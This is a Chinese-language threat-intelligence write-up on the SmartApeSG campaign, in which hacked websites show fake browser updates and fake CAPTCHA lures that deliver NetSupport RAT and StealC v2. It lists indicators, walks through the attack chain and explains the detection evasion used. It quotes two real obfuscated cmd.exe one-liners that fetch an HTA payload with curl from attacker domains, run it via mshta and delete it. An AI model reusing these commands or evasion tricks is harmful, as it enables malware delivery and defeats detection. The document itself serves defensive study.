# [事件] SmartApeSG 被黑网站注入假浏览器更新与假验证投递窃密木马

* **攻击类型**：ClickFix 命令诱导与假浏览器更新（FakeUpdate / Fake CAPTCHA）投递远控与窃密木马
* **活跃时间与地区**：2023 年 6 月首次在野发现（2023 年 8 月 Trellix 首次公开披露、2023 年 10 月 Proofpoint 梳理演化、2025 年 8 月 Broadcom 披露 ClickFix 变体并关联 Blumira 混淆技术分析）· 全球范围针对被入侵合法网站访客的广谱投毒 · 3 个阶段攻击链（无直接群发钓鱼邮件，主要依赖搜索、书签、常规邮件或社媒自然访问被入侵网站触发；Blumira 案例中恶意 HTA 执行约 30 分钟后即部署持久化远控）
* **涉事软件与样本**：
  * **威胁组织/集群别名**：SmartApeSG（亦被追踪为 ZPHP、HANEYMANEY；由 Walmart Global Tech 研究员 Jonathan McCay 命名）
  * **伪装载体**：Google Chrome 等浏览器官方更新提示横幅、Fake CAPTCHA 人机验证页面
  * **恶意载荷家族**：NetSupport RAT / NetSupport Manager（滥用合法签名远控工具 `client32.exe`）、StealC v2、Lumma Stealer、Remcos RAT、Sectop RAT
  * **相关域名与注入路径**：`qeravito[.]com`（`/hj/call`）、`pelgiron[.]com`（`/v1/user/py`）；第一阶段注入脚本请求路径 `/cdn/wds.min.php`、`/cdn-js/wds.min.php`、`/cdn/zwmrqqgqnaww.php`、`/cdn/zwewmrqqgqnaww.php` 及 `/zwewmrqqgqnaww.php?reqtime=<epoch time>`
  * **C2 基础设施特征**：Team Cymru 基础设施分析显示 SmartApeSG 与 NetSupport RAT C2 集群存在共享特征，包括重叠的 X.509 证书及托管于摩尔多瓦 IP 的管理基础设施
  * **本地落地文件路径**：`C:\Users\<user>\AppData\Local\heal.hta`、`C:\Users\<user>\AppData\Local\Beesggr.hta`
  * **已知样本哈希（SHA-256，Proofpoint ZPHP 披露）**：
    * `e9580370160d39ef010dfdbfa614820cfe464507ce344a11bcbe760902297c8f`
    * `0b28e9df9daf8a3d0aa3dc8a066a34134916dfacd9ba5d25d78e097525f66492`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：合法网站被注入恶意脚本与后台流量过滤

* **行为序列与强迫交互**：
  1. 攻击者事先入侵各类合法网站，在其 HTML 代码中注入简单的异步脚本对象（`<script>`）。当终端用户通过常规邮件链接、搜索引擎结果、社交媒体或直接输入网址访问这些可信站点时，恶意脚本在后台静默触发。
  2. 在 ZPHP / SmartApeSG 早期的假更新变体中，注入脚本向攻击者控制的第二阶段域名发起异步请求（路径为 `/cdn/wds.min.php` 或 `/cdn-js/wds.min.php`），返回高度混淆的 JavaScript 代码。
  3. 该混淆脚本尝试在页面中创建 `iframe`，并向 `/zwewmrqqgqnaww.php?reqtime=<epoch time>` 发起第二次请求，对访客浏览器指纹与请求特征进行严格过滤（拦截安全研究人员或沙箱分析请求），仅对符合目标条件的用户返回后续诱骗界面。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为后台异步脚本加载与静默访客过滤，页面外观尚未被覆盖）。

#### 阶段 2：页面覆写弹出假浏览器更新或假 CAPTCHA 诱导界面

* **行为序列与强迫交互**：
  1. **变体 A（FakeUpdate 假浏览器更新路线）**：通过过滤的浏览器会话被注入的 JavaScript 覆写当前网页视觉内容，显示高度仿冒用户当前所用浏览器（如 Google Chrome）开发商风格的更新通知横幅或全屏提示，利用用户「仅从已知可信网站接受更新」的安全意识反向实施欺骗。
  2. **变体 B（ClickFix 假人机验证路线，2025 年 8 月 Broadcom 等报告披露）**：被黑网站向访客展示伪造的 CAPTCHA 人机验证页面，配合 ClickFix 样式的交互引导脚本，诱导用户认为必须执行特定验证修复步骤才能继续访问目标页面。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * **假浏览器更新诱导（Proofpoint 报告转述）**：被黑页面覆写后以 Chrome 等浏览器开发商名义向访客发出通知，声称「其浏览器软件需要更新」（informing them that their browser software needs to be updated），并弹出「浏览器更新」（a prompt to download a "browser update"）下载引导。
> * **假人机验证诱导（Broadcom / Blumira 报告转述）**：被入侵网站展示伪造的 CAPTCHA 验证页及 ClickFix / FakeUpdate 样式交互提示，诱导访客相信需按页面指引运行验证命令或下载更新文件以完成校验。

#### 阶段 3：用户脱离浏览器沙箱手动触发混淆命令或伪装安装包

* **行为序列与强迫交互**：
  1. **ClickFix 命令执行路径（Blumira 实测案例）**：受害者受假 CAPTCHA / ClickFix 引导，将隐藏的恶意命令粘贴至 Windows「运行」对话框（`Win + R`）、开始菜单或命令行并回车执行，表现为由 `C:\WINDOWS\Explorer.EXE` 直接拉起 `C:\WINDOWS\system32\cmd.exe`（完全脱离浏览器沙箱限制）。
  2. 命令行启动后通过 `/c start "" /min C:\WINDOWS\system32\cmd.exe /v:on /c "..."` 开启最小化隐藏窗口与延迟环境变量扩展（`/v:on`），在运行时逐字符拼接出 `curl` 与 `mshta` 命令。
  3. 拼接后的 `curl -s -L -o` 从攻击者基础设施（如 `qeravito[.]com/hj/call` 或 `pelgiron[.]com/v1/user/py`）静默下载 `.hta` 载荷至 `C:\Users\<user>\AppData\Local\heal.hta` 或 `Beesggr.hta`，随后由 `^m^s^h^t^a^` 还原出的 `mshta` 以当前登录用户权限执行，并在执行完成后立即通过 `del` 删除磁盘上的 `.hta` 文件以阻碍取证。
  4. **FakeUpdate 文件下载路径（Proofpoint 早期案例）**：用户点击伪装更新按钮后，下载由 Base64 编码还原生成的 `.zip` 压缩包，内部通常包含用于拉取 NetSupport RAT 的恶意 `.js` 脚本，或直接包含用于加载 Lumma Stealer 的可执行文件（`.exe`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体步骤提示原话（报告仅记录交互结果为用户在浏览器外手动触发执行，且执行窗口通过 `/min` 最小化隐藏）。

#### 阶段 4：植入 NetSupport RAT 建立持久化并投递 StealC v2 窃密

* **行为序列与强迫交互**：
  1. 初始 HTA 或 JS 脚本成功执行后，攻击者首先在受感染主机上部署远程访问木马 **NetSupport RAT / NetSupport Manager**。
  2. 在 Blumira 调查的事件中，约在初始 HTA 执行 **30 分钟后**，攻击者将合法、带有数字签名的远控程序 `client32.exe` 释放至非标准路径（如 `AppData`、`Temp` 或 `Downloads` 等用户可写目录而非 `Program Files`）并启动运行，以此伪装正常管理工具规避传统杀软查杀并建立长期持久化远程控制。
  3. 在获得稳定远程控制权后，攻击者继续向主机投递第二阶段窃密木马 **StealC v2**（以及同集群在近期扩展使用的 Remcos RAT、Sectop RAT 或 Lumma Stealer），全面窃取本地保存的凭据、浏览器敏感数据及主机资料。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为全后台静默植入与数据回传，无前端用户交互文案）。

---

### 真实样本静态逆向与代码对抗特征

1. **变量索引提取混淆（DOSfuscation - Variable Index Extraction，Blumira 披露）**：
   * 攻击者在单行 `cmd.exe /v:on /c` 命令中将随机干扰字符串写入环境变量，再利用延迟扩展语法 `!var:~offset,length!` 在运行时逐字符拼出 `curl`（明文 `curl` 字样从未出现在进程创建日志的命令行中）：
   ```bat
   "C:\WINDOWS\system32\cmd.exe" /c start "" /min C:\WINDOWS\system32\cmd.exe /v:on /c "set pss=ycyyruyly&set nff=C:\Users\<user>\AppData\Local\heal.hta&call !pss:~1,1!!pss:~5,1!!pss:~4,1!!pss:~7,1! -s -L -o !nff! qeravito[.]com/hj/call&&^m^s^h^t^a^ !nff!&&del !nff!"
   ```
   ```bat
   "C:\WINDOWS\system32\cmd.exe" /c start "" /min C:\WINDOWS\system32\cmd.exe /v:on /c "set s=ycyyruyly&set a=C:\Users\<user>\AppData\Local\Beesggr.hta&call !s:~1,1!!s:~5,1!!s:~4,1!!s:~7,1! -s -L -o !a! pelgiron[.]com/v1/user/py&&^m^s^h^t^a^ !a!&&del !a!"
   ```
   * 其中 `pss=ycyyruyly` 的索引提取映射关系为：`!pss:~1,1!` → `c`、`!pss:~5,1!` → `u`、`!pss:~4,1!` → `r`、`!pss:~7,1!` → `l`。由于仅在 `cmd.exe` 会话内部运行时解析，即便开启了 Sysmon Event ID 1 或 Windows 4688 完整命令行审计，日志中仍仅记录混淆态字符串。

2. **脱字符转义绕过（Caret Escape Insertion）与阅后即焚清理**：
   * 针对执行 HTA 载荷的 `mshta`，攻击者插入 `cmd.exe` 转义符 `^` 写作 `^m^s^h^t^a^`；命令行解析器会在执行前剥离 `^` 还原为 `mshta`，从而绕过直接匹配字面量 `"mshta"` 的进程检测规则。
   * 整条链条在 `/min` 最小化窗口中串行执行 `curl` 下载、`mshta` 执行与 `del !nff!` / `del !a!` 自删除，缩短磁盘驻留窗口以干扰取证。

3. **合法签名远控滥用（LOLBin / Signed RAT Abuse）与 Symantec 检测签名**：
   * 最终驻留载荷选用具有合法数字签名的商业远控工具 NetSupport Manager（`client32.exe`），但运行目录偏离常规 `Program Files` 而在 `AppData\Local` 等路径下启动。
   * Broadcom / Symantec 披露的关联检测特征包括：`ACM.Ps-CPE!g2`、`ACM.Ps-Enc!g1`、`Infostealer`、`Trojan.Malmsi`、`WS.Reputation.1` 以及针对访问 Let's Encrypt 签发站点的可疑进程网络审计规则；Emerging Threats 规则包含 `ET EXPLOIT_KIT ZPHP Domain in (DNS Lookup/TLS SNI)`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [SmartApeSG uses fake CAPTCHAs to deploy NetSupport RAT and StealC v2 - Broadcom](https://www.broadcom.com/support/security-center/protection-bulletin/smartapesg-uses-fake-captchas-to-deploy-netsupport-rat-and-stealc-v2)
  * [Beware Fake Browser Updates: TA569, Rogueraticate & More - Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/are-you-sure-your-browser-date-current-landscape-fake-browser-updates)
  * [SmartApeSG Returns with Unique Obfuscation Techniques - Blumira](https://www.blumira.com/blog/smartapesg-returns-with-unique-obfuscation-techniques)
